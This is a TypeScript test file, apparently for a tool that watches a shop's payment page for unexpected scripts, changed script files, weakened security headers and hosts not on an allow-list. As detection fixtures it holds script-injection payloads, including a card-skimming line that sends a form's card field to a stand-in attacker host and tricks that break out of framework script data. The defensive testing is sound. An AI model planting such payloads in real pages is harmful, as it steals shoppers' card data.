import { test } from 'node:test';
import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import { readFileSync } from 'node:fs';
import { runInNewContext } from 'node:vm';
import { comparePaymentPage, FIXED, fixedPart, listed, readPaymentPage, type FileRead, type PageSnapshot } from './payment-page.ts';
import { paymentLine, type PayPage } from './ui/payment-line.ts';

const SITE = 'https://shop.example.test', ALLOWED = ['challenges.cloudflare.com', '*.cards.example.test'], NOW = '2026-12-20T11:00:00.000Z';
const OWN = '(function(w){w.guard=1})(window)';
let n = 0;
/** A page as our sites send it: a new nonce each time, the framework's own scripts, one script of the site. */
function page(extra = '', o: { headers?: Record<string, string | null>; flight?: string } = {}) {
  const nonce = Buffer.from(`nonce-${++n}`).toString('base64');
  const h: Record<string, string | null> = { 'content-security-policy': `default-src 'self'; script-src 'self' 'nonce-${nonce}' 'strict-dynamic' https://challenges.cloudflare.com https://*.cards.example.test; frame-ancestors 'none'`,
    'strict-transport-security': 'max-age=31536000', 'x-content-type-options': 'nosniff', 'referrer-policy': 'strict-origin', ...o.headers };
  const headers = new Headers(); for (const [k, v] of Object.entries(h)) if (v !== null) headers.set(k, v.replace('NONCE', nonce));
  const html = `<html><head><script src="/_next/static/chunks/a1.js" async="" nonce="${nonce}"></script><script nonce="${nonce}">${OWN}</script><script type="application/ld+json">{"at":"${n}"}</script></head><body><svg viewBox="0 0 1 1"><path d="M0 0"/></svg>`
    + `<script nonce="${nonce}">(self.__next_f=self.__next_f||[]).push([0])</script><script nonce="${nonce}">self.__next_f.push([1,${JSON.stringify(`request ${n} static/chunks/b2.js ${o.flight ?? ''}`)}])</script>${extra.replaceAll('NONCE', nonce)}</body></html>`;
  return { site: SITE, headers, html };
}
const read = (extra = '', o: Parameters<typeof page>[1] = {}) => readPaymentPage(page(extra, o));
const shas = (list: string[], edit: Record<string, FileRead> = {}): Record<string, FileRead> => ({ ...Object.fromEntries(list.map((f) => [f, { sha: `sha of ${f}`, modified: Date.parse('2026-12-19') }])), ...edit });
async function run(last: PageSnapshot | null, extra = '', o: Parameters<typeof page>[1] & { version?: string; files?: Record<string, FileRead> } = {}) {
  const r = await read(extra, o);
  return comparePaymentPage(r, shas(r.files, o.files), { version: o.version ?? 'v1', now: NOW, allowed: ALLOWED, last });
}
const first = (await run(null)).snapshot;

test('a page that did not change gives no cause, however its request differs', async () => {
  assert.deepEqual((await run(null)).causes, []);
  assert.deepEqual(Object.keys(first.files), ['/_next/static/chunks/a1.js', '/_next/static/chunks/b2.js']);
  for (const extra of ['', '<script nonce="NONCE">$RC("B:0","S:0")</script>', '<script nonce="NONCE">requestAnimationFrame(function(){$RT=performance.now()});</script>', '<script src="/cdn-cgi/scripts/x/email-decode.min.js" nonce="NONCE"></script>',
    '<script nonce="NONCE">(self.__next_s=self.__next_s||[]).push([0,{"id":"x"}])</script>', '<script src="https://challenges.cloudflare.com/turnstile/v0/api.js" nonce="NONCE"></script>']) assert.deepEqual((await run(first, extra)).causes, [], extra);
});

test('a script that is not ours is named, with a release and without one', async () => {
  for (const version of ['v1', 'v2']) for (const bad of ['<script src="https://evil.example.test/x.js" nonce="NONCE"></script>', '<script/src=//evil.example.test></script>', '<script src=//evil.example.test></script>', '<script>steal()</script>',
    '<script nonce="NONCE">fetch("https://evil.example.test/?"+document.forms[0].card.value)</script>', '<script src="/uploads/x.js"></script>', '<script>steal()', '<svg><script href="https://evil.example.test/x.js"></script></svg>',
    '<script>self.__next_f.push([1,"</script x><script nonce=abc= src=//evil.example.test/x.js>"])</script>', '<script>self.__next_f.push([1,"<!--<script>"])</script>', '<script type="text/javascript" type="application/json">steal()</script>',
    '<script>self.__next_f.push([1,"x"]);steal()</script>', '<script>$RC("B:0","S:0");steal()</script>', '<script src="data:text/javascript,steal()"></script>'])
    assert.ok((await run(first, bad, { version })).causes.length > 0, `${version} ${bad}`);
  assert.match((await run(first, '', { flight: '["$","script",null,{"src":"https://evil.example.test/x.js"}]' })).causes.join(), /evil\.example\.test, which is not on the list/);
  // a new script of the page with the page's own key: only a release brings one
  const own = '<script nonce="NONCE">newGuard()</script>';
  assert.match((await run(first, own)).causes.join(), /not on the list \(10 characters/);
  assert.deepEqual((await run(first, own, { version: 'v2' })).causes, []);
});

test('script files: a change needs a release', async () => {
  const a = '/_next/static/chunks/a1.js', changed = { files: { [a]: { sha: 'other', modified: null } } };
  assert.deepEqual((await run(first, '', changed)).causes, [`a script file changed without a release: ${a}`]);
  const v2 = await run(first, '', { ...changed, version: 'v2' });
  assert.deepEqual(v2.causes, []); assert.equal(v2.snapshot.files[a], 'other'); assert.equal(v2.snapshot.at, NOW);
  // a switch in Settings shows a part of the same release; a file put there later is something else
  const more = '<script src="/_next/static/chunks/game.js" nonce="NONCE"></script>', g = '/_next/static/chunks/game.js';
  const shown = await run(first, more); assert.deepEqual(shown.causes, []);
  assert.deepEqual((await run(shown.snapshot)).snapshot.files, shown.snapshot.files);
  for (const modified of [Date.parse('2026-12-21'), null]) assert.deepEqual((await run(first, more, { files: { [g]: { sha: 'x', modified } } })).causes, [`a new script file without a release: ${g}`]);
});

test('headers: a changed or missing one is named, also with a release; a new one is not', async () => {
  const csp = (s: string) => ({ headers: { 'content-security-policy': s } });
  const wide = "default-src 'self'; script-src 'self' 'nonce-NONCE' 'strict-dynamic' https://challenges.cloudflare.com https://*.cards.example.test https://evil.example.test; frame-ancestors 'none'";
  assert.deepEqual((await run(first, '', { ...csp(wide), version: 'v2' })).causes, ['the content-security-policy header changed with version v2: script-src adds https://evil.example.test', 'a script may come from evil.example.test, which is not on the list']);
  assert.deepEqual((await run(first, '', { headers: { 'strict-transport-security': null } })).causes, ['the strict-transport-security header is missing']);
  assert.deepEqual((await run(first, '', { headers: { 'x-frame-options': 'DENY' } })).causes, []);
  assert.match((await run(null, '', { headers: { 'content-security-policy': null } })).causes[0]!, /content-security-policy header is missing/);
  assert.match((await run(null, '', csp("script-src 'self' 'unsafe-inline' *"))).causes.join(), /without a key.*come from \*, which/);
});

test('what the owner accepted is expected from then on', async () => {
  const odd = '<script src="/uploads/x.js"></script>', seen = await run(first, odd);
  assert.ok(seen.causes.length); assert.deepEqual((await run(seen.snapshot, odd)).causes, []);
});

test('a place on the list', () => {
  assert.ok(listed('a.cards.example.test', ALLOWED) && listed('*.cards.example.test', ALLOWED));
  for (const h of ['cards.example.test.evil.test', 'evilcards.example.test', '*', 'https:', 'http://a.cards.example.test']) assert.ok(!listed(h, ALLOWED), h);
});

test('the fixed scripts of React, made again from the installed package', () => {
  const react = readFileSync(new URL('../../node_modules/next/dist/compiled/react-dom/cjs/react-dom-server.node.production.js', import.meta.url), 'utf8');
  const texts = [...react.matchAll(/stringToPrecomputedChunk\(\s*('(?:\\.|[^'\\])*'|"(?:\\.|[^"\\])*")\s*\)/g)].map((m) => String(runInNewContext(m[1]!)))
    .filter((t) => /^(\$R[SBX]=|requestAnimationFrame\()/.test(t)).map((t) => createHash('sha256').update(fixedPart(t.endsWith('("') ? `${t}a","b")` : t)).digest('hex'));
  assert.deepEqual([...new Set(texts)].sort(), Object.entries(FIXED).filter(([, why]) => why.startsWith('React')).map(([k]) => k).sort());
});

test('the line on the Businesses page', () => {
  const p = (x: Partial<PayPage> = {}): PayPage => ({ business: 'ajar', path: '/pay/x', result: 'same', causes: [], checked_at: '2026-12-26T11:10:00Z', good_at: null, again: false, ...x }), now = '2026-12-26T18:00:00Z';
  assert.equal(paymentLine([p({ checked_at: '2026-12-26T12:00:00Z' }), p()], true, now), 'checked today at 6:10 a.m.: as expected');
  assert.equal(paymentLine([p({ checked_at: '2026-12-25T11:10:00Z' })], true, now), 'checked Dec 25, 6:10 a.m.: as expected');
  assert.equal(paymentLine([p(), p({ result: 'changed', causes: ['a script file changed'] })], true, now), 'checked today at 6:10 a.m.: a script file changed');
  assert.match(paymentLine([p({ result: 'unreadable', causes: ['the page answered 502'] })], true, now), /^could not be read today at 6:10 a\.m\. \(the page answered 502\)/);
  assert.equal(paymentLine([p({ result: null, checked_at: null })], true, now), 'not checked yet');
  assert.match(paymentLine([p()], false, now), /from the day the site is live/); assert.match(paymentLine([], true, now), /do not pay/);
});
